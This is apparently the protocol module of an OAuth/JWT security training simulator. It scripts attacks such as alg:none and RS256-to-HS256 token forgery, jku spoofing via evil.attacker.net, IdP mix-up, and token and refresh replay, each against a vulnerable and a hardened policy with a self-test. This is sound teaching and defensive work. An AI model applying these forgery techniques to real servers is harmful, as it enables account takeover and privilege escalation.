      const attackerCode = createAuthorizationCode(session, {
        codeChallenge: session.pkce ? session.pkce.codeChallenge : null,
        codeChallengeMethod: session.pkce ? session.pkce.method : null
      });
      session.scratch.attackerCode = attackerCode;
      recordExchange(session, {
        step: 1,
        actorFrom: "ATTACKER_PROXY",
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: true,
        kind: "intercept",
        request: {
          method: "GET",
          url: ORIGINS.AUTH_SERVER + "/authorize",
          query: {
            response_type: "code",
            client_id: CLIENT_ID,
            redirect_uri: REGISTERED_REDIRECT_URI,
            note: "Attacker authorizes under attacker_99 and omits state parameter"
          }
        },
        response: {
          status: 302,
          statusText: "Found",
          headers: { Location: `${REGISTERED_REDIRECT_URI}?code=${attackerCode}` }
        }
      });
      return session;
    }

    if (session.step === 2) {
      recordExchange(session, {
        step: 2,
        actorFrom: "ATTACKER_PROXY",
        actorTo: "CLIENT_SPA",
        interceptedByAttacker: true,
        kind: p.enforceStateCsrf ? "blocked" : "intercept",
        request: {
          method: "GET",
          url: `${REGISTERED_REDIRECT_URI}?code=${session.scratch.attackerCode}`,
          headers: { Referer: ORIGINS.ATTACKER_PROXY + "/csrf-trap.html" },
          body: { expectedVictimState: session.stateToken, receivedState: null }
        },
        response: p.enforceStateCsrf
          ? {
              status: 400,
              statusText: "Bad Request",
              body: {
                error: "invalid_state_csrf",
                error_description: "Callback missing bound CSRF state parameter; session binding aborted."
              }
            }
          : { status: 200, statusText: "Callback Accepted Without State Check", body: { warning: "No state validation performed" } }
      });

      if (p.enforceStateCsrf) {
        setBlocked(session, {
          httpStatus: 400,
          actor: "CLIENT_SPA",
          summary: "Client detected missing/mismatched CSRF state on callback and aborted before exchanging attacker's code."
        });
      }
      return session;
    }

    if (session.step === 3) {
      const ex = await finalizeTokenExchange(session, {
        code: session.scratch.attackerCode,
        redirectUri: REGISTERED_REDIRECT_URI,
        codeVerifier: session.pkce ? session.pkce.codeVerifier : undefined,
        dpopKey: session.keys.clientDpop
      });
      recordExchange(session, {
        step: 3,
        actorFrom: "CLIENT_SPA",
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: true,
        kind: ex.ok ? "breach" : "blocked",
        request: {
          method: "POST",
          url: ORIGINS.AUTH_SERVER + "/token",
          body: { grant_type: "authorization_code", code: session.scratch.attackerCode }
        },
        response: { status: ex.status, statusText: ex.ok ? "OK" : "Bad Request", body: ex.body }
      });
      if (!ex.ok) {
        setBlocked(session, { httpStatus: ex.status, actor: "AUTH_SERVER", summary: ex.body.error_description });
      }
      return session;
    }

    if (session.step === 4) {
      const res = await callVaultWithTrace(session, {
        step: 4,
        actorFrom: "CLIENT_SPA",
        signer: session.keys.clientDpop,
        interceptedByAttacker: true,
        extraResponseFields: { boundIdentity: "attacker_99 linked to victim browser session" }
      });
      if (res.status === 200) {
        setBreached(session, {
          httpStatus: 200,
          actor: "CLIENT_SPA",
          summary: "Victim browser redeemed Attacker's authorization code without CSRF state binding, hijacking session linkage.",
          data: { linkedAccount: "attacker_99", vault: res.body }
        });
      } else {
        setBlocked(session, { httpStatus: res.status, actor: "RESOURCE_SERVER", summary: res.body.error_description });
      }
      return session;
    }
    return session;
  }

  async function stepJwtForgery(session, isKeyConfusion) {
    const p = session.policy;
    if (session.step === 1) {
      const legit = await issueAccessToken(session.keys, {
        sub: "user_42",
        scope: "profile:read",
        dpopJkt: p.requireDpopBinding ? session.keys.clientDpop.jkt : null
      });
      session.scratch.legitToken = legit;
      session.activeJwt = legit;
      recordExchange(session, {
        step: 1,
        actorFrom: "AUTH_SERVER",
        actorTo: "CLIENT_SPA",
        interceptedByAttacker: false,
        kind: "legit",
        request: { method: "POST", url: ORIGINS.AUTH_SERVER + "/token" },
        response: {
          status: 200,
          statusText: "OK",
          body: { access_token: legit, sub: "user_42", scope: "profile:read" }
        }
      });
      return session;
    }

    if (session.step === 2) {
      recordExchange(session, {
        step: 2,
        actorFrom: "ATTACKER_PROXY",
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: true,
        kind: "intercept",
        request: {
          method: "GET",
          url: ORIGINS.AUTH_SERVER + (isKeyConfusion ? "/.well-known/jwks.json" : "/token-inspect")
        },
        response: {
          status: 200,
          statusText: "OK",
          body: isKeyConfusion
            ? { jwks: session.keys.asKey.jwks, pemPreview: session.keys.asKey.publicKeyPem }
            : { capturedTokenHeader: C.parseJwt(session.scratch.legitToken).header }
        }
      });
      return session;
    }

    if (session.step === 3) {
      const now = Math.floor(Date.now() / 1000);
      const forgedPayload = {
        iss: ORIGINS.AUTH_SERVER,
        sub: "admin_01",
        aud: AUDIENCE,
        client_id: CLIENT_ID,
        scope: "profile:read vault:read vault:admin",
        iat: now,
        exp: now + 300
      };
      // Bind attacker's DPoP key if DPoP is enabled so Scenarios #5/#6 isolate jwtVerifyMode cleanly.
      if (p.requireDpopBinding) {
        forgedPayload.cnf = { jkt: session.keys.attackerDpop.jkt };
      }

      const forgedJwt = isKeyConfusion
        ? await C.signJwtHs256({ typ: "JWT", alg: "HS256" }, forgedPayload, session.keys.asKey.publicKeyPem)
        : C.createUnsignedJwt({ typ: "JWT", alg: "none" }, forgedPayload);

      session.activeJwt = forgedJwt;
      recordExchange(session, {
        step: 3,
        actorFrom: "ATTACKER_PROXY",
        actorTo: "ATTACKER_PROXY",
        interceptedByAttacker: true,
        kind: "intercept",
        request: {
          method: "FORGE",
          url: "local://jwt-workbench",
          body: {
            technique: isKeyConfusion ? "RS256 -> HS256 using canonical AS SPKI PEM" : "alg: \"none\" signature strip",
            escalatedSub: "admin_01"
          }
        },
        response: { status: 200, statusText: "Forged JWT Ready", body: { forged_access_token: forgedJwt } }
      });
      return session;
    }

    if (session.step === 4) {
      const res = await callVaultWithTrace(session, {
        step: 4,
        actorFrom: "ATTACKER_PROXY",
        signer: session.keys.attackerDpop,
        interceptedByAttacker: true
      });

      if (res.status === 200) {
        setBreached(session, {
          httpStatus: 200,
          actor: "RESOURCE_SERVER",
          summary: isKeyConfusion
            ? "Vulnerable RS treated AS public RSA PEM as an HMAC-SHA256 secret and granted admin_01 vault access."
            : "Vulnerable RS accepted unsigned alg:\"none\" token and granted admin_01 vault access.",
          data: res.body
        });
      } else {
        setBlocked(session, {
          httpStatus: res.status,
          actor: "RESOURCE_SERVER",
          summary: res.body.error_description
        });
      }
      return session;
    }
    return session;
  }

  async function stepIdpMixup(session) {
    const p = session.policy;
    if (session.step === 1) {
      session.pkce = await C.generatePkce(p.pkceMode);
      session.scratch.expectedIss = ORIGINS.ROGUE_IDP;
      recordExchange(session, {
        step: 1,
        actorFrom: "ATTACKER_PROXY",
        actorTo: "CLIENT_SPA",
        interceptedByAttacker: true,
        kind: "intercept",
        request: {
          method: "GET",
          url: ORIGINS.CLIENT_SPA + "/login?idp=rogue",
          body: { clientSessionExpectedIss: ORIGINS.ROGUE_IDP, actualRedirectedAs: ORIGINS.AUTH_SERVER }
        },
        response: {
          status: 302,
          statusText: "Found",
          headers: { Location: ORIGINS.AUTH_SERVER + "/authorize?client_id=" + CLIENT_ID }
        }
      });
      return session;
    }

    if (session.step === 2) {
      const code = createAuthorizationCode(session, {
        codeChallenge: session.pkce ? session.pkce.codeChallenge : null,
        codeChallengeMethod: session.pkce ? session.pkce.method : null
      });
      const callbackUrl = p.enforceIssValidation
        ? `${REGISTERED_REDIRECT_URI}?code=${code}&state=${session.stateToken}&iss=${encodeURIComponent(ORIGINS.AUTH_SERVER)}`
        : `${REGISTERED_REDIRECT_URI}?code=${code}&state=${session.stateToken}`;

      recordExchange(session, {
        step: 2,
        actorFrom: "AUTH_SERVER",
        actorTo: "CLIENT_SPA",
        interceptedByAttacker: false,
        kind: "legit",
        request: { method: "GET", url: ORIGINS.AUTH_SERVER + "/authorize" },
        response: {
          status: 302,
          statusText: "Found",
          headers: { Location: callbackUrl },
          body: { code, issIncluded: p.enforceIssValidation ? ORIGINS.AUTH_SERVER : null }
        }
      });
      return session;
    }

    if (session.step === 3) {
      if (p.enforceIssValidation) {
        recordExchange(session, {
          step: 3,
          actorFrom: "CLIENT_SPA",
          actorTo: "CLIENT_SPA",
          interceptedByAttacker: false,
          kind: "blocked",
          request: {
            method: "CHECK",
            url: ORIGINS.CLIENT_SPA + "/callback",
            body: { expectedIss: ORIGINS.ROGUE_IDP, callbackIss: ORIGINS.AUTH_SERVER }
          },
          response: {
            status: 400,
            statusText: "Bad Request",
            body: {
              error: "invalid_issuer_mixup",
              error_description: "Callback iss (auth.idp.internal) != session expected issuer (evil-idp.attacker.net)."
            }
          }
        });
        setBlocked(session, {
          httpStatus: 400,
          actor: "CLIENT_SPA",
          summary: "RFC 9207 iss mismatch detected at Client callback; aborted before leaking code to rogue IdP."
        });
        return session;
      }

      // Without iss validation, Client sends legitimate AS code to Rogue IdP's /token endpoint.
      recordExchange(session, {
        step: 3,
        actorFrom: "CLIENT_SPA",
        actorTo: "ROGUE_IDP",
        interceptedByAttacker: true,
        kind: "intercept",
        request: {
          method: "POST",
          url: ORIGINS.ROGUE_IDP + "/token",
          body: {
            grant_type: "authorization_code",
            client_id: CLIENT_ID,
            code: session.activeCode,
            ...(session.pkce ? { code_verifier: session.pkce.codeVerifier } : {})
          }
        },
        response: { status: 200, statusText: "Stolen by Rogue IdP", body: { capturedCode: session.activeCode } }
      });
      return session;
    }

    if (session.step === 4) {
      const ex = await finalizeTokenExchange(session, {
        code: session.activeCode,
        redirectUri: REGISTERED_REDIRECT_URI,
        codeVerifier: session.pkce ? session.pkce.codeVerifier : undefined,
        dpopKey: session.keys.attackerDpop
      });
      if (!ex.ok) {
        recordExchange(session, {
          step: 4,
          actorFrom: "ATTACKER_PROXY",
          actorTo: "AUTH_SERVER",
          interceptedByAttacker: true,
          kind: "blocked",
          request: { method: "POST", url: ORIGINS.AUTH_SERVER + "/token", body: { code: session.activeCode } },
          response: { status: ex.status, statusText: "Bad Request", body: ex.body }
        });
        setBlocked(session, { httpStatus: ex.status, actor: "AUTH_SERVER", summary: ex.body.error_description });
        return session;
      }
      const res = await callVaultWithTrace(session, {
        step: 4,
        actorFrom: "ATTACKER_PROXY",
        signer: session.keys.attackerDpop,
        interceptedByAttacker: true
      });
      if (res.status === 200) {
        setBreached(session, {
          httpStatus: 200,
          actor: "CLIENT_SPA",
          summary: "Missing iss parameter caused Client to transmit valid code (+ PKCE verifier) to Rogue IdP, granting Attacker access.",
          data: res.body
        });
      } else {
        setBlocked(session, { httpStatus: res.status, actor: "RESOURCE_SERVER", summary: res.body.error_description });
      }
      return session;
    }
    return session;
  }

  async function stepDpopReplay(session) {
    const p = session.policy;
    if (session.step === 1) {
      const token = await issueAccessToken(session.keys, {
        dpopJkt: p.requireDpopBinding ? session.keys.clientDpop.jkt : null
      });
      session.activeJwt = token;
      recordExchange(session, {
        step: 1,
        actorFrom: "CLIENT_SPA",
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: false,
        kind: "legit",
        request: { method: "POST", url: ORIGINS.AUTH_SERVER + "/token" },
        response: {
          status: 200,
          statusText: "OK",
          body: {
            access_token: token,
            token_type: p.requireDpopBinding ? "DPoP" : "Bearer",
            bound_jkt: p.requireDpopBinding ? session.keys.clientDpop.jkt : null
          }
        }
      });
      return session;
    }

    if (session.step === 2) {
      await callVaultWithTrace(session, {
        step: 2,
        actorFrom: "CLIENT_SPA",
        signer: session.keys.clientDpop,
        interceptedByAttacker: false,
        kindOverride: "legit"
      });
      return session;
    }

    if (session.step === 3) {
      recordExchange(session, {
        step: 3,
        actorFrom: "CLIENT_SPA",
        actorTo: "ATTACKER_PROXY",
        interceptedByAttacker: true,
        kind: "intercept",
        request: {
          method: "LEAK",
          url: ORIGINS.ATTACKER_PROXY + "/stolen-token",
          body: { leaked_access_token: session.activeJwt, note: "Attacker lacks Client private ECDSA P-256 key." }
        },
        response: { status: 200, statusText: "Token Captured", body: { attackerJkt: session.keys.attackerDpop.jkt } }
      });
      return session;
    }

    if (session.step === 4) {
      const res = await callVaultWithTrace(session, {
        step: 4,
        actorFrom: "ATTACKER_PROXY",
        signer: session.keys.attackerDpop,
        interceptedByAttacker: true
      });
      if (res.status === 200) {
        setBreached(session, {
          httpStatus: 200,
          actor: "RESOURCE_SERVER",
          summary: "Without DPoP sender-constraining, stolen Bearer token worked seamlessly from evil.attacker.net.",
          data: res.body
        });
      } else {
        setBlocked(session, {
          httpStatus: res.status,
          actor: "RESOURCE_SERVER",
          summary: "RS rejected replay: " + res.body.error_description
        });
      }
      return session;
    }
    return session;
  }

  async function stepRefreshReplay(session) {
    const p = session.policy;
    if (session.step === 1) {
      const famId = "fam_" + C.randomB64Url(4);
      const rt1 = "rt_" + C.randomB64Url(10);
      session.refreshFamilies[famId] = {
        revoked: false,
        tokens: { [rt1]: { used: false } }
      };
      session.scratch.famId = famId;
      session.scratch.rt1 = rt1;
      const token = await issueAccessToken(session.keys, {
        dpopJkt: p.requireDpopBinding ? session.keys.clientDpop.jkt : null
      });
      session.activeJwt = token;
      recordExchange(session, {
        step: 1,
        actorFrom: "CLIENT_SPA",
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: false,
        kind: "legit",
        request: { method: "POST", url: ORIGINS.AUTH_SERVER + "/token", body: { grant_type: "authorization_code" } },
        response: {
          status: 200,
          statusText: "OK",
          body: { access_token: token, refresh_token: rt1, family: famId }
        }
      });
      return session;
    }

    if (session.step === 2) {
      const fam = session.refreshFamilies[session.scratch.famId];
      const rt1 = session.scratch.rt1;
      const rt2 = p.rotateRefreshTokens ? ("rt_" + C.randomB64Url(10)) : rt1;
      if (p.rotateRefreshTokens) {
        fam.tokens[rt1].used = true;
        fam.tokens[rt2] = { used: false };
      }
      session.scratch.rt2 = rt2;
      const rotatedAccess = await issueAccessToken(session.keys, {
        dpopJkt: p.requireDpopBinding ? session.keys.clientDpop.jkt : null
      });
      session.activeJwt = rotatedAccess;
      recordExchange(session, {
        step: 2,
        actorFrom: "CLIENT_SPA",
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: true,
        kind: "intercept",
        request: {
          method: "POST",
          url: ORIGINS.AUTH_SERVER + "/token",
          body: { grant_type: "refresh_token", refresh_token: rt1 }
        },
        response: {
          status: 200,
          statusText: "OK",
          body: {
            access_token: rotatedAccess,
            refresh_token: rt2,
            note: "Attacker captured prior refresh_token rt_1 from device/storage backup."
          }
        }
      });
      return session;
    }

    if (session.step === 3) {
      const fam = session.refreshFamilies[session.scratch.famId];
      const rt1 = session.scratch.rt1;
      const reuseDetected = p.rotateRefreshTokens && fam.tokens[rt1] && fam.tokens[rt1].used;

      if (reuseDetected) {
        fam.revoked = true;
        recordExchange(session, {
          step: 3,
          actorFrom: "ATTACKER_PROXY",
          actorTo: "AUTH_SERVER",
          interceptedByAttacker: true,
          kind: "blocked",
          request: {
            method: "POST",
            url: ORIGINS.AUTH_SERVER + "/token",
            body: { grant_type: "refresh_token", refresh_token: rt1 }
          },
          response: {
            status: 400,
            statusText: "Bad Request",
            body: {
              error: "invalid_grant",
              error_description: "Refresh token reuse detected; entire token family revoked.",
              revokedFamily: session.scratch.famId
            }
          }
        });
        setBlocked(session, {
          httpStatus: 400,
          actor: "AUTH_SERVER",
          summary: "AS detected replay of rotated refresh token and revoked the entire token family."
        });
        return session;
      }

      const freshAccess = await issueAccessToken(session.keys, {
        dpopJkt: p.requireDpopBinding ? session.keys.attackerDpop.jkt : null
      });
      session.activeJwt = freshAccess;
      recordExchange(session, {
        step: 3,
        actorFrom: "ATTACKER_PROXY",
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: true,
        kind: "breach",
        request: {
          method: "POST",
          url: ORIGINS.AUTH_SERVER + "/token",
          body: { grant_type: "refresh_token", refresh_token: rt1 }
        },
        response: {
          status: 200,
          statusText: "OK",
          body: { access_token: freshAccess, note: "Non-rotated refresh token accepted repeatedly." }
        }
      });
      return session;
    }

    if (session.step === 4) {
      const res = await callVaultWithTrace(session, {
        step: 4,
        actorFrom: "ATTACKER_PROXY",
        signer: session.keys.attackerDpop,
        interceptedByAttacker: true
      });
      if (res.status === 200) {
        setBreached(session, {
          httpStatus: 200,
          actor: "AUTH_SERVER",
          summary: "Reusable refresh_token allowed Attacker to mint a fresh access_token and read /api/vault.",
          data: res.body
        });
      } else {
        setBlocked(session, { httpStatus: res.status, actor: "RESOURCE_SERVER", summary: res.body.error_description });
      }
      return session;
    }
    return session;
  }

  async function stepJwtJkuSpoof(session) {
    const p = session.policy;
    if (!session.keys.attackerAsKey) {
      session.keys.attackerAsKey = await C.generateAsKeypair("evil-key-01");
    }
    const evilJwksUrl = ORIGINS.ATTACKER_PROXY + "/.well-known/jwks.json";

    if (session.step === 1) {
      recordExchange(session, {
        step: 1,
        actorFrom: "ATTACKER_PROXY",
        actorTo: "ATTACKER_PROXY",
        interceptedByAttacker: true,
        kind: "intercept",
        request: { method: "HOST", url: evilJwksUrl },
        response: {
          status: 200,
          statusText: "Rogue JWKS Published",
          body: session.keys.attackerAsKey.jwks
        }
      });
      return session;
    }

    if (session.step === 2) {
      const now = Math.floor(Date.now() / 1000);
      const forgedPayload = {
        iss: ORIGINS.AUTH_SERVER,
        sub: "admin_01",
        aud: AUDIENCE,
        client_id: CLIENT_ID,
        scope: "profile:read vault:read vault:admin",
        iat: now,
        exp: now + 300
      };
      // Bind attacker's DPoP key if DPoP is enabled so #10 isolates pinJwksUri cleanly.
      if (p.requireDpopBinding) {
        forgedPayload.cnf = { jkt: session.keys.attackerDpop.jkt };
      }
      const forgedJwt = await C.signJwtRs256(
        { alg: "RS256", typ: "JWT", kid: session.keys.attackerAsKey.kid, jku: evilJwksUrl },
        forgedPayload,
        session.keys.attackerAsKey
      );
      session.activeJwt = forgedJwt;
      recordExchange(session, {
        step: 2,
        actorFrom: "ATTACKER_PROXY",
        actorTo: "ATTACKER_PROXY",
        interceptedByAttacker: true,
        kind: "intercept",
        request: { method: "FORGE", url: "local://jwt-workbench", body: { jku: evilJwksUrl, sub: "admin_01" } },
        response: { status: 200, statusText: "Signed with Attacker RSA Key", body: { forged_access_token: forgedJwt } }
      });
      return session;
    }

    if (session.step === 3) {
      if (p.pinJwksUri) {
        const res = await callVaultWithTrace(session, {
          step: 3,
          actorFrom: "ATTACKER_PROXY",
          signer: session.keys.attackerDpop,
          interceptedByAttacker: true
        });
        setBlocked(session, {
          httpStatus: res.status,
          actor: "RESOURCE_SERVER",
          summary: res.body.error_description
        });
        return session;
      }

      recordExchange(session, {
        step: 3,
        actorFrom: "RESOURCE_SERVER",
        actorTo: "ATTACKER_PROXY",
        interceptedByAttacker: true,
        kind: "intercept",
        request: { method: "GET", url: evilJwksUrl, body: { reason: "Unpinned RS trusted header.jku from JWT" } },
        response: { status: 200, statusText: "Fetched Attacker JWKS", body: session.keys.attackerAsKey.jwks }
      });
      return session;
    }

    if (session.step === 4) {
      const res = await callVaultWithTrace(session, {
        step: 4,
        actorFrom: "ATTACKER_PROXY",
        signer: session.keys.attackerDpop,
        interceptedByAttacker: true
      });
      if (res.status === 200) {
        setBreached(session, {
          httpStatus: 200,
          actor: "RESOURCE_SERVER",
          summary: "Unpinned RS fetched attacker's JWKS from header.jku and trusted a forged RS256 admin_01 token.",
          data: res.body
        });
      } else {
        setBlocked(session, { httpStatus: res.status, actor: "RESOURCE_SERVER", summary: res.body.error_description });
      }
      return session;
    }
    return session;
  }

  /**
   * Compare a BREACHED session and a replayed BLOCKED session after flipping `controlKey`.
   * @param {object} beforeSession
   * @param {object} afterSession
   * @param {string} controlKey
   */
  function diffSessions(beforeSession, afterSession, controlKey) {
    const ctrl = CONTROLS.find((c) => c.key === controlKey);
    const beforeEx = beforeSession.exchanges || [];
    const afterEx = afterSession.exchanges || [];
    let pivotIdx = afterEx.findIndex((ex, i) => {
      const prev = beforeEx[i];
      return !prev || prev.response.status !== ex.response.status || prev.actorTo !== ex.actorTo || prev.kind !== ex.kind;
    });
    if (pivotIdx < 0) pivotIdx = Math.max(0, afterEx.length - 1);
    const bEx = beforeEx[pivotIdx] || beforeEx[beforeEx.length - 1];
    const aEx = afterEx[pivotIdx] || afterEx[afterEx.length - 1];
    return {
      controlKey,
      controlLabel: ctrl ? ctrl.label : controlKey,
      beforeValue: beforeSession.policy[controlKey],
      afterValue: afterSession.policy[controlKey],
      beforeStatus: beforeSession.outcome ? `${beforeSession.outcome.status} (${beforeSession.outcome.httpStatus})` : "N/A",
      afterStatus: afterSession.outcome ? `${afterSession.outcome.status} (${afterSession.outcome.httpStatus})` : "N/A",
      pivotStep: aEx ? aEx.step : pivotIdx + 1,
      beforeSummary: bEx ? `${bEx.request.method} ${bEx.request.url} -> ${bEx.response.status}` : "N/A",
      afterSummary: aEx ? `${aEx.request.method} ${aEx.request.url} -> ${aEx.response.status} (${(aEx.response.body && aEx.response.body.error) || aEx.response.statusText})` : "N/A"
    };
  }

  /** Run a `flowSession` to completion (steps `1..4`). */
  async function runAllSteps(session) {
    while (!session.done && session.step < 4) {
      await advanceStep(session);
    }
    return session;
  }

  /**
   * Run the built-in 30-assertion cryptographic and protocol exploit verification matrix.
   * @param {object} [existingKeys] - Optional `{ asKey, clientDpop, attackerDpop }`.
   */
  async function runSelfTest(existingKeys) {
    const keys = existingKeys || {
      asKey: await C.generateAsKeypair("key-2026-01"),
      attackerAsKey: await C.generateAsKeypair("evil-key-01"),
      clientDpop: await C.generateDpopKeypair("client"),
      attackerDpop: await C.generateDpopKeypair("attacker")
    };
    if (!keys.attackerAsKey) {
      keys.attackerAsKey = await C.generateAsKeypair("evil-key-01");
    }

    const results = [];
    const check = (name, pass, detail) => {
      results.push({ name, pass: Boolean(pass), detail });
    };

    for (const sc of SCENARIOS) {
      const vulnSession = await runAllSteps(createFlowSession(sc.id, VULNERABLE_POLICY, keys));
      check(
        `#${sc.num} ${sc.id} [Vulnerable -> BREACHED]`,
        vulnSession.outcome && vulnSession.outcome.status === "BREACHED",
        vulnSession.outcome ? vulnSession.outcome.status : "no outcome"
      );

      const hardSession = await runAllSteps(createFlowSession(sc.id, HARDENED_POLICY, keys));
      check(
        `#${sc.num} ${sc.id} [Hardened -> BLOCKED]`,
        hardSession.outcome && hardSession.outcome.status === "BLOCKED",
        hardSession.outcome ? `${hardSession.outcome.status} (${hardSession.outcome.httpStatus})` : "no outcome"
      );

      const isolatedPolicy = { ...HARDENED_POLICY, [sc.controlKey]: VULNERABLE_POLICY[sc.controlKey] };
      const isoSession = await runAllSteps(createFlowSession(sc.id, isolatedPolicy, keys));
      check(
        `#${sc.num} ${sc.id} [Isolated '${sc.controlKey}' -> BREACHED]`,
        isoSession.outcome && isoSession.outcome.status === "BREACHED",
        isoSession.outcome ? isoSession.outcome.status : "no outcome"
      );
    }

    // UTF-8 Base64URL non-ASCII round-trip check
    const utf8Sample = "admin_🚀_日本語_é";
    const roundTripped = C.b64UrlToUtf8(C.utf8ToB64Url(utf8Sample));
    check("UTF-8 Base64URL round-trip", roundTripped === utf8Sample, roundTripped);

    // Key rotation invalidation check
    const oldJwt = await issueAccessToken(keys);
    const rotatedKey = await C.generateAsKeypair("key-2026-02");
    const afterRotate = await C.verifyJwt(oldJwt, {
      asKey: rotatedKey,
      jwtVerifyMode: "STRICT_RS256",
      expectedIss: ORIGINS.AUTH_SERVER,
      expectedAud: AUDIENCE
    });
    check("AS key rotation invalidates prior kid JWT", afterRotate.sigValid === false, afterRotate.sigReason);

    // Single-use authorization code replay check
    const codeSess = createFlowSession(null, HARDENED_POLICY, keys);
    const onceCode = createAuthorizationCode(codeSess, {});
    const firstUse = await finalizeTokenExchange(codeSess, { code: onceCode, redirectUri: REGISTERED_REDIRECT_URI, dpopKey: keys.clientDpop });
    const replayUse = await finalizeTokenExchange(codeSess, { code: onceCode, redirectUri: REGISTERED_REDIRECT_URI, dpopKey: keys.clientDpop });
    check(
      "Single-use authorization code rejects replay",
      firstUse.ok === true && replayUse.ok === false && replayUse.status === 400,
      replayUse.body ? replayUse.body.error_description : "unexpected"
    );

    // Tampered RS256 payload check
    const jwtParts = oldJwt.split(".");
    const forgedPayload = C.jsonToB64Url({ ...C.parseJwt(oldJwt).payload, sub: "admin_01" });
    const tamperedJwt = `${jwtParts[0]}.${forgedPayload}.${jwtParts[2]}`;
    const tamperedVerify = await C.verifyJwt(tamperedJwt, { asKey: keys.asKey, jwtVerifyMode: "STRICT_RS256" });
    check(
      "Tampered RS256 payload rejected with ERR_INVALID_SIG",
      tamperedVerify.sigValid === false && tamperedVerify.code === "ERR_INVALID_SIG",
      `${tamperedVerify.code}: ${tamperedVerify.sigReason}`
    );

    // Expired token enforcement & ignoreExp override check
    const expiredJwt = await issueAccessToken(keys, { ttlSec: -30, dpopJkt: keys.clientDpop.jkt });
    const expiredDenied = await probeVault(expiredJwt, HARDENED_POLICY, keys, { ignoreExp: false });
    const expiredReplayed = await probeVault(expiredJwt, HARDENED_POLICY, keys, { ignoreExp: true });
    check(
      "Expired token blocked by default and allowed with ignoreExp",
      expiredDenied.status === 401 && expiredReplayed.status === 200,
      `default=${expiredDenied.status}, ignoreExp=${expiredReplayed.status}`
    );

    // DPoP htm mismatch check
    const badHtmProof = await C.createDpopProof(keys.clientDpop, { htm: "POST", htu: VAULT_URL });
    const dpopHtmCheck = await C.verifyDpopProof(badHtmProof, { htm: "GET", htu: VAULT_URL });
    check(
      "DPoP proof rejects wrong HTTP method (htm)",
      dpopHtmCheck.ok === false && dpopHtmCheck.code === "ERR_DPOP_HTM_MISMATCH",
      `${dpopHtmCheck.code}: ${dpopHtmCheck.reason}`
    );

    // Refresh token family revocation check
    const famSess = await runAllSteps(createFlowSession("refresh_replay", HARDENED_POLICY, keys));
    const famObj = famSess.refreshFamilies[famSess.scratch.famId];
    check(
      "Refresh reuse detection revokes entire token family",
      Boolean(famObj && famObj.revoked === true),
      famObj ? `revoked=${famObj.revoked}` : "missing family"
    );

    // External JWT auditor check
    const badExt = C.createUnsignedJwt({ alg: "none", jku: "https://evil.attacker.net/jwks.json" }, { sub: "ext_1", password: "123" });
    const extAudit = C.auditExternalJwt(badExt);
    const codes = new Set(extAudit.findings.map((f) => f.code));
    check(
      "External JWT auditor detects alg:none, jku, missing exp, and PII",
      extAudit.isExternal && codes.has("AUD_ALG_NONE") && codes.has("AUD_HEADER_KEY_INJECTION") && codes.has("AUD_NO_EXP") && codes.has("AUD_SENSITIVE_CLAIM"),
      Array.from(codes).join(", ")
    );

    const passed = results.filter((r) => r.pass).length;
    return { ok: passed === results.length, passed, total: results.length, results };
  }

  TL.Protocol = {
    ORIGINS,
    REGISTERED_REDIRECT_URI,
    CLIENT_ID,
    AUDIENCE,
    VAULT_URL,
    HARDENED_POLICY,
    VULNERABLE_POLICY,
    CONTROLS,
    SCENARIOS,
    computeCompliance,
    issueAccessToken,
    probeVault,
    createFlowSession,
    advanceStep,
    runAllSteps,
    diffSessions
  };
  TL.runSelfTest = runSelfTest;
})(typeof window !== "undefined" ? window : globalThis);
